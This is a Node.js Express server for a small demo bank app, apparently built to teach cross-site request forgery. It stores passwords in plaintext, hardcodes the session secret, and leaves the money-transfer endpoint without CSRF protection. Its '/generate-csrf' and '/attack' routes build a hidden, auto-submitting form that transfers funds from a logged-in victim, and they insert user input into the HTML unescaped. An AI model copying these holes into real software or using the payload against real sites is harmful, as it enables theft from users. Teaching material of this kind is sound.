const express = require('express');
const session = require('express-session');
const bodyParser = require('body-parser');

const app = express();
const port = 4000;


let users = {};
let transactions = [];

app.use(bodyParser.urlencoded({ extended: true }));
app.use(session({
  secret: 'hemlig nyckel',
  resave: false,
  saveUninitialized: true,
  cookie: { secure: false } 
}));

app.set('view engine', 'ejs');

app.get('/', (req, res) => {
    if (req.session.user) {
      res.redirect('/dashboard');
    } else {
      res.redirect('/login');
    }
  });


app.get('/register', (req, res) => {
    if (req.session.user) {
      return res.redirect('/dashboard'); 
    }
    res.render('register');
  });

app.post('/register', (req, res) => {
  const { username, password } = req.body;
  if (users[username]) {
    return res.send('Användarnamnet är redan taget.');
  }
  users[username] = { password, balance: 1000 }; 
  res.redirect('/login');
});


app.get('/login', (req, res) => {
    if (req.session.user) {
      return res.redirect('/dashboard'); 
    }
    res.render('login');
  });

  app.get('/csrf', (req, res) => {
    res.render('csrf', { generatedHtml: '', link: '' });
  });

  app.post('/generate-csrf', (req, res) => {
    const { toUser, amount } = req.body;
    const baseUrl = `${req.protocol}://${req.get('host')}`;
    const link = `${baseUrl}/attack?to=${toUser}&amount=${amount}`;
    const generatedHtml = `<form action="${baseUrl}/transfer" method="POST" style="display:none;">
<input type="hidden" name="to" value="${toUser}" />
<input type="hidden" name="amount" value="${amount}" />
<input type="submit" value="Skicka Pengar" /></form>
<script>document.forms[0].submit();<\/script>`;
    res.render('csrf', { generatedHtml, link });
  });

  app.get('/attack', (req, res) => {
    const { to, amount } = req.query;
    const baseUrl = `${req.protocol}://${req.get('host')}`; 
    const generatedHtml = `<form action="${baseUrl}/transfer" method="POST" style="display:none;">
    <input type="hidden" name="to" value="${to}" />
    <input type="hidden" name="amount" value="${amount}" />
    <input type="submit" value="Skicka Pengar" /></form>
    <script>document.forms[0].submit();<\/script>`;
        res.render('attack', { generatedHtml });
  });

app.post('/login', (req, res) => {
  const { username, password } = req.body;
  const user = users[username];
  if (!user || user.password !== password) {
    return res.send('Felaktigt användarnamn eller lösenord. <a href="/">Tillbaka</a>');
  }
  req.session.user = username;
  res.redirect('/dashboard');
});


app.get('/dashboard', (req, res) => {
    if (!req.session.user) {
      return res.redirect('/login');
    }
    const userTransactions = transactions.filter(t => t.from === req.session.user || t.to === req.session.user);
    const userList = Object.keys(users).filter(username => username !== req.session.user);
    res.render('dashboard', {
      user: users[req.session.user],
      username: req.session.user,
      transactions: userTransactions,
      query: req.query,
      users: userList 
    });
  });
app.post('/transfer', (req, res) => {
  if (!req.session.user) {
    return res.send('Du måste vara inloggad.');
  }
  const { to, amount } = req.body;
  const amountNumber = Number(amount);
  if (!users[to] || amountNumber <= 0) {
    return res.redirect('/dashboard?error=wrong');
  }
  if (users[req.session.user].balance < amountNumber) {
    return res.redirect('/dashboard?error=nofunds');
  }
  users[req.session.user].balance -= amountNumber;
  users[to].balance += amountNumber;
  transactions.push({ from: req.session.user, to, amount: amountNumber });
  res.redirect('/dashboard');
});

app.listen(port, () => {
  console.log(`Bankservern körs på ${port}`);
});